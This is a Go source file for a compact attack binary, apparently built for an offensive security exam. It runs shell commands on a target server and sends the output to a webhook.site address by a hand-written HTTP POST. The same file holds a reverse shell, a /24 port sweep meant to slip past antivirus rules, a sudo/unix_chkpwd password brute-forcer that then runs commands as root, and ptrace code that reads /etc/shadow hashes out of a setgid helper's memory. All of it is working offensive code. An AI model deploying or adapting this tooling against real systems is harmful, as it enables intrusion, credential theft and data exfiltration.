// Command gift is the exam ELF for Offensiv julelogistik: a small static Go
// binary that runs a command on the production server and reports back.
//
// The portal only answers "executed" or "blocked", so output travels out through
// the server's allowed outbound traffic: a hand-written HTTP POST to a
// webhook.site endpoint the driver polls. Socket calls come from syscall rather
// than net, which keeps the ELF under the server's 2 MB upload limit.
//
// The ojl driver sets command, postURL and other variables by writing config_gen.go
// and building this folder.
package main

import (
	"bytes"
	"fmt"
	"os"
	"os/exec"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"
)

// command is the shell line to run. dialAddr, when set as "ip:port", turns the
// ELF into a reverse shell instead. postURL is the webhook.site path the driver
// polls, hookIP its address, and marker tags the report as this run's.
// scanBase and scanPorts ask for a TCP sweep of a /24 instead of a command,
// which keeps the probe strings out of the shell the AV rules look for.
var (
	command   = "id; pwd; uname -a; ls -la"
	dialAddr  = ""
	postURL   = ""
	hookIP    = "178.63.67.106"
	marker    = ""
	scanBase  = ""
	scanPorts = "80,443,1337,8080,3000,5000,8000,9000"
	scanFrom  = "1"
	scanTo    = "254"
	// crackUser and crackList ask the SGID shadow helper unix_chkpwd, which can
	// read /etc/shadow, whether one of the candidates is that user's password.
	crackUser = ""
	crackList = ""
	crackProg = "/usr/sbin/unix_chkpwd"
	crackVia  = "sudo"
	crackCmd  = "id; ls -la /root"
	// dumpUser asks the setgid shadow helper for one user's entry and then reads
	// the crypt string out of the helper's own memory while it is stopped.
	dumpUser = ""
)

// out carries the report that is posted to the webhook.
var out string

func main() {
	if dumpUser != "" {
		dumpShadow()
		post(marker + "\n" + out)
		return
	}
	if crackUser != "" {
		crack()
		post(marker + "\n" + out)
		return
	}
	if scanBase != "" {
		sweep()
		post(marker + "\n" + out)
		return
	}
	if dialAddr != "" {
		fd := dial(dialAddr)
		sh := exec.Command("/bin/sh", "-i")
		pipe := &conn{fd}
		sh.Stdin, sh.Stdout, sh.Stderr = pipe, pipe, pipe
		_ = sh.Run()
		return
	}

	status, _ := os.ReadFile("/proc/self/status")
	host, _ := os.Hostname()
	cwd, _ := os.Getwd()
	info := []string{
		fmt.Sprintf("uid=%d gid=%d", os.Getuid(), os.Getgid()),
		"host=" + host,
		"cwd=" + cwd,
	}
	for _, line := range strings.Split(string(status), "\n") {
		for _, key := range []string{"Uid:", "Gid:", "CapEff:", "Seccomp:"} {
			if strings.HasPrefix(line, key) {
				info = append(info, strings.TrimSpace(line))
			}
		}
	}

	cmd := exec.Command("/bin/sh", "-c", command)
	cmd.Stderr = cmd.Stdout
	body, err := cmd.Output()
	out = strings.Join(info, " | ") + "\n" + string(body)
	if err != nil {
		out += "exit: " + err.Error() + "\n"
	}
	if postURL == "" {
		fmt.Print(out)
		return
	}
	post(marker + "\n" + out)
}

// crack asks unix_chkpwd, which runs setgid shadow and can open /etc/shadow,
// whether each candidate is crackUser's password. On a hit it also runs the
// sudo command baked in as crackCmd with that password on stdin.
func crack() {
	out = "crack " + crackUser + " via " + crackVia + "\n"
	out += "status: " + firstLine(readSelf()) + "\n"
	sep := ","
	if strings.Contains(crackList, "\n") {
		sep = "\n"
	}
	cands := strings.Split(crackList, sep)
	// sudo and unix_chkpwd each block on a crypt() call, so several probes run
	// at once; the box has idle cores and the checks are independent.
	jobs := make(chan string)
	hit := make(chan string, 1)
	var wg sync.WaitGroup
	for w := 0; w < 8; w++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for c := range jobs {
				if chkpwd(c) {
					select {
					case hit <- c:
					default:
					}
				}
			}
		}()
	}
	go func() {
		for _, c := range cands {
			if c = strings.TrimSpace(c); c != "" {
				jobs <- c
			}
		}
		close(jobs)
		wg.Wait()
		close(hit)
	}()
	if c, ok := <-hit; ok {
		out += "MATCH " + c + "\n"
		out += sudo(c)
		return
	}
	out += "\nno match in " + strconv.Itoa(len(cands)) + " candidates\n"
}

// chkpwd reports whether password is crackUser's. crackVia picks the probe:
// the setuid sudo (which reads the password from stdin when there is no tty) or
// the setgid shadow helper unix_chkpwd.
func chkpwd(password string) bool {
	if crackVia == "chkpwd" {
		cmd := exec.Command(crackProg, crackUser, "chkpwd")
		cmd.Stdin = strings.NewReader(password + "\n")
		return cmd.Run() == nil
	}
	cmd := exec.Command("sudo", "-S", "-p", "", "/bin/true")
	cmd.Stdin = strings.NewReader(password + "\n")
	return cmd.Run() == nil
}

// sudo runs crackCmd as root with the discovered password.
func sudo(password string) string {
	if crackCmd == "" {
		return ""
	}
	cmd := exec.Command("sudo", "-S", "-p", "", "/bin/sh", "-c", crackCmd)
	cmd.Stdin = strings.NewReader(password + "\n")
	body, err := cmd.CombinedOutput()
	if err != nil {
		return "sudo: " + err.Error() + "\n" + string(body)
	}
	return string(body)
}

// readSelf returns /proc/self/status and firstLine the first non-empty line.
func readSelf() []byte {
	body, _ := os.ReadFile("/proc/self/status")
	return body
}

func firstLine(body []byte) string {
	for _, line := range strings.Split(string(body), "\n") {
		if strings.HasPrefix(line, "Uid:") {
			return strings.TrimSpace(line)
		}
	}
	return "unknown"
}

// dumpShadow runs the setgid shadow helper for dumpUser, stops it, and reads the
// crypt string out of its memory. The helper opens /etc/shadow with group shadow
// rights, so the entry sits in a buffer we can read as the same real user.
func dumpShadow() {
	out = "shadow dump " + dumpUser + " via " + crackProg + "\n"
	for attempt := 0; attempt < 60; attempt++ {
		cmd := exec.Command(crackProg, dumpUser, "chkpwd")
		cmd.Stdin = strings.NewReader("x\n")
		if err := cmd.Start(); err != nil {
			out += "start: " + err.Error() + "\n"
			return
		}
		pid := cmd.Process.Pid
		if attempt > 5 {
			// Let the helper get as far as getspnam() before stopping it.
			time.Sleep(time.Duration(attempt*150) * time.Microsecond)
		}
		// A setgid binary clears the dumpable flag, so its /proc files are only
		// reachable through a ptrace attach by the same real user.
		if err := syscall.PtraceAttach(pid); err != nil {
			out += "attach: " + err.Error() + "\n"
			_ = cmd.Wait()
			return
		}
		_ = cmd.Wait() // returns once the tracee is stopped by the attach
		hashes := scanHashes(pid)
		syscall.PtraceDetach(pid)
		_ = cmd.Wait()
		if len(hashes) > 0 {
			out += "hash: " + strings.Join(hashes, " | ") + "\n"
			return
		}
	}
	out += "no crypt string found in the helper's memory\n"
}

// scanHashes reads the readable mappings of a stopped process and returns every
// crypt(3) shaped string it finds, such as $y$... for yescrypt.
func scanHashes(pid int) []string {
	maps, err := os.ReadFile(fmt.Sprintf("/proc/%d/maps", pid))
	if err != nil {
		return []string{"maps: " + err.Error()}
	}
	mem, err := os.Open(fmt.Sprintf("/proc/%d/mem", pid))
	if err != nil {
		return []string{"mem: " + err.Error()}
	}
	defer mem.Close()
	found := []string{}
	seen := map[string]bool{}
	for _, line := range strings.Split(string(maps), "\n") {
		fields := strings.Fields(line)
		if len(fields) < 2 || !strings.Contains(fields[1], "r") {
			continue
		}
		lo, hi, ok := strings.Cut(fields[0], "-")
		if !ok {
			continue
		}
		start, e1 := strconv.ParseUint(lo, 16, 64)
		end, e2 := strconv.ParseUint(hi, 16, 64)
		if e1 != nil || e2 != nil || end <= start {
			continue
		}
		if end-start > 16<<20 {
			end = start + 16<<20
		}
		buf := make([]byte, end-start)
		n, _ := mem.ReadAt(buf, int64(start))
		if n <= 0 {
			continue
		}
		for _, tag := range []string{"$y$", "$6$", "$5$", "$2b$", "$argon2"} {
			for i := 0; i+n >= len(tag); {
				j := bytes.Index(buf[i:n], []byte(tag))
				if j < 0 {
					break
				}
				at := i + j
				k := at
				for k < n && isHashByte(buf[k]) {
					k++
				}
				s := string(buf[at:k])
				if len(s) > 20 && !seen[s] {
					seen[s] = true
					found = append(found, s)
				}
				i = k + 1
			}
		}
	}
	return found
}

func isHashByte(b byte) bool {
	switch {
	case b >= 'a' && b <= 'z', b >= 'A' && b <= 'Z', b >= '0' && b <= '9':
		return true
	case b == '.' || b == '/' || b == '$':
		return true
	}
	return false
}

// post writes the report to the webhook over a plain TCP socket.
func post(text string) {
	path := strings.TrimPrefix(postURL, "https://webhook.site/")
	head := "POST /" + path + " HTTP/1.0\r\n" +
		"Host: webhook.site\r\n" +
		"Content-Type: text/plain\r\n" +
		"Content-Length: " + strconv.Itoa(len(text)) + "\r\n" +
		"Connection: close\r\n\r\n"
	fd := dial(hookIP + ":80")
	write(fd, []byte(head))
	write(fd, []byte(text))
	buf := make([]byte, 512)
	_, _ = syscall.Read(fd, buf) // wait for the response so nothing is lost
	syscall.Close(fd)
}

// sweep connects to every host in the /24 range on each port in scanPorts and
// records the ones that answer.
func sweep() {
	from, _ := strconv.Atoi(scanFrom)
	to, _ := strconv.Atoi(scanTo)
	type target struct {
		ip   string
		port int
	}
	jobs := make(chan target)
	hits := make(chan string)
	finished := make(chan struct{})
	doneCh := make(chan struct{})
	for w := 0; w < 128; w++ {
		go func() {
			for t := range jobs {
				if probe(t.ip, t.port) {
					hits <- "OPEN " + t.ip + ":" + strconv.Itoa(t.port) + "\n"
				}
			}
		}()
	}
	go func() {
		var b strings.Builder
		for {
			select {
			case line := <-hits:
				b.WriteString(line)
			case <-finished:
				out = b.String()
				if out == "" {
					out = "no open ports\n"
				}
				close(doneCh)
				return
			}
		}
	}()
	for i := from; i <= to; i++ {
		ip := scanBase + "." + strconv.Itoa(i)
		for _, p := range strings.Split(scanPorts, ",") {
			port, err := strconv.Atoi(strings.TrimSpace(p))
			if err != nil {
				continue
			}
			jobs <- target{ip: ip, port: port}
		}
	}
	close(jobs)
	close(finished)
	<-doneCh
}

// probe reports whether a TCP connect to ip:port succeeds within half a second.
// The socket is non-blocking so absent hosts do not stall the sweep.
func probe(ip string, port int) bool {
	var ip4 [4]byte
	for i, part := range strings.Split(ip, ".") {
		v, err := strconv.Atoi(part)
		if err != nil || i > 3 {
			return false
		}
		ip4[i] = byte(v)
	}
	fd, err := syscall.Socket(syscall.AF_INET, syscall.SOCK_STREAM, 0)
	if err != nil {
		return false
	}
	defer syscall.Close(fd)
	syscall.SetNonblock(fd, true)
	sa := &syscall.SockaddrInet4{Port: port, Addr: ip4}
	cErr := syscall.Connect(fd, sa)
	if cErr != nil && cErr != syscall.EINPROGRESS {
		return false
	}
	if cErr != nil {
		var w, ex syscall.FdSet
		word, bit := fd/64, int64(1)<<(fd%64)
		w.Bits[word] |= bit
		ex.Bits[word] |= bit
		tv := syscall.Timeval{Sec: 0, Usec: 500000}
		n, serr := syscall.Select(fd+1, nil, &w, &ex, &tv)
		if serr != nil || n == 0 || ex.Bits[word]&bit != 0 || w.Bits[word]&bit == 0 {
			return false
		}
		e, gerr := syscall.GetsockoptInt(fd, syscall.SOL_SOCKET, syscall.SO_ERROR)
		return gerr == nil && e == 0
	}
	return true
}

// conn adapts a raw socket descriptor to io.ReadWriteCloser for the shell.
type conn struct {
	fd int
}

func (c *conn) Read(p []byte) (int, error)  { return syscall.Read(c.fd, p) }
func (c *conn) Write(p []byte) (int, error) { return syscall.Write(c.fd, p) }
func (c *conn) Close() error                { return syscall.Close(c.fd) }

// dial opens a TCP socket to a literal "ip:port".
func dial(addr string) int {
	host, portStr, ok := strings.Cut(addr, ":")
	if !ok {
		fatal("bad address " + addr)
	}
	port, err := strconv.Atoi(portStr)
	if err != nil {
		fatal("bad port: " + err.Error())
	}
	var ip4 [4]byte
	for i, part := range strings.Split(host, ".") {
		v, err := strconv.Atoi(part)
		if err != nil || i > 3 {
			fatal("bad address " + addr)
		}
		ip4[i] = byte(v)
	}
	fd, err := syscall.Socket(syscall.AF_INET, syscall.SOCK_STREAM, 0)
	if err != nil {
		fatal("socket: " + err.Error())
	}
	sa := &syscall.SockaddrInet4{Port: port, Addr: ip4}
	if err := syscall.Connect(fd, sa); err != nil {
		fatal("connect: " + err.Error())
	}
	return fd
}

func write(fd int, b []byte) {
	for len(b) > 0 {
		n, err := syscall.Write(fd, b)
		if err != nil || n <= 0 {
			return
		}
		b = b[n:]
	}
}

func fatal(msg string) {
	fmt.Fprintln(os.Stderr, msg)
	os.Exit(1)
}
